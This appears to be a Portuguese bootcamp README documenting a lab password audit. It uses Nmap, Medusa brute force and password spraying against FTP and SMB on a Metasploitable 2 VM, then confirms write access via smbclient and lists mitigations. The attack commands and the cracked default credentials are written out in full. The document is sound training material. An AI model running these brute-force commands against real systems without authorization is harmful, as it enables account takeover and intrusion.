# 🔐 Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Nmap](https://img.shields.io/badge/Nmap-4682B4?style=for-the-badge&logo=nmap&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-8B0000?style=for-the-badge&logo=target&logoColor=white)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)

Projeto prático do **Bootcamp Santander — Cibersegurança do Zero à Prática (DIO)**.

Este repositório documenta uma auditoria de senhas em ambiente controlado, usando a ferramenta **Medusa** no **Kali Linux** contra a máquina vulnerável **Metasploitable 2**. O objetivo é demonstrar como ataques de força bruta e *password spraying* exploram senhas fracas — e, principalmente, **como se defender deles**.

> ⚠️ **Aviso legal:** todos os testes foram realizados em um laboratório pessoal e isolado (rede *host-only*), em máquinas de minha propriedade. Executar estas técnicas contra sistemas de terceiros sem autorização é crime (Lei nº 12.737/2012).

---

## 1. Objetivo

Simular ataques de força bruta de senhas em diferentes serviços de rede (FTP e SMB), compreender como a ferramenta Medusa opera, validar os acessos obtidos e propor medidas de mitigação — exercitando tanto o papel ofensivo (**Red Team**) quanto o defensivo (**Blue Team**).

## 2. Ambiente de laboratório

| Máquina | Papel | Rede |
|---|---|---|
| **Kali Linux** | Atacante | Host-only (`192.168.56.102`) |
| **Metasploitable 2** | Alvo | Host-only (`192.168.56.101`) |

- Virtualização: **Oracle VirtualBox**, rede **Host-only** para isolar o alvo.
- **Snapshots** criados antes dos testes.

## 3. Reconhecimento (Nmap)

```bash
nmap -sV 192.168.56.101
```

| Porta | Serviço | Versão |
|---|---|---|
| 21 | FTP | vsftpd 2.3.4 |
| 22 | SSH | OpenSSH 4.7p1 |
| 80 | HTTP | Apache 2.2.8 |
| 139/445 | SMB | Samba 3.x |

## 4. Cenário 1 — Força bruta em FTP

Testar todas as combinações de usuário × senha contra o FTP (porta 21).

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp
```

**Resultado:**
```
ACCOUNT FOUND: [ftp] User: msfadmin  Password: msfadmin  [SUCCESS]
ACCOUNT FOUND: [ftp] User: service   Password: service   [SUCCESS]
```

Duas credenciais quebradas, ambas com senha igual ao usuário. O serviço não possui bloqueio por tentativas.

![Força bruta FTP](images/medusa-ftp.png)

## 5. Cenário 2 — Enumeração SMB + Password Spraying

### 5.1 Enumeração de usuários (sem senha)
```bash
nmap --script smb-enum-users -p 139,445 192.168.56.101
```
A maioria das contas estava desativada; apenas `msfadmin`, `user` e `service` eram contas ativas.

### 5.2 Ataque de senha no SMB
```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M smbnt
```

**Resultado:**
```
ACCOUNT FOUND: [smbnt] User: msfadmin  Password: msfadmin  [SUCCESS (ADMIN$ - Access Allowed)]
```

Credencial descoberta com acesso ao compartilhamento administrativo **ADMIN$**.

![Ataque SMB](images/medusa-smb.png)

> **Password spraying:** usando `-p user` (uma senha única) em vez de `-P` (lista), também foi possível descobrir a credencial `user:user`, testando uma senha comum em vários usuários sem bloquear contas.

![Password spraying SMB](images/medusa-smb-spraying.png)

## 6. Validação de acesso (smbclient)

```bash
smbclient //192.168.56.101/tmp -U user
smb: \> put prova.txt      # acesso de ESCRITA confirmado
smb: \> ls                 # arquivo aparece no alvo
smb: \> rm prova.txt       # limpeza do rastro (boa prática)
```

O acesso de escrita é crítico: permitiria plantar malware ou um backdoor. Classificação de **severidade alta**.

## 7. Wordlists utilizadas

Os arquivos `usuarios.txt` e `senhas.txt` estão neste repositório.

## 8. Medidas de mitigação (defesa)

| Vulnerabilidade | Mitigação |
|---|---|
| Senhas fracas / iguais ao usuário | Política de senhas fortes |
| Tentativas ilimitadas | Bloqueio após X tentativas + fail2ban |
| Só senha | MFA (múltiplos fatores) |
| Contas padrão ativas | Desativar/renomear contas padrão |
| Ataque passa despercebido | Monitorar `/var/log/auth.log` |

## 9. Conclusão

Este laboratório demonstrou como senhas fracas são o elo mais frágil de um sistema: em segundos, múltiplas credenciais foram comprometidas, levando a acesso de leitura e escrita no alvo. O principal aprendizado é que **cada ataque tem uma defesa correspondente** — aprender o ataque serve para saber proteger.

---

### 👤 Autor
**Gabriel Gomes Moura** — estudante de Segurança da Informação
🔗 [LinkedIn](https://linkedin.com/in/gabriel-moura-a92a233ba)
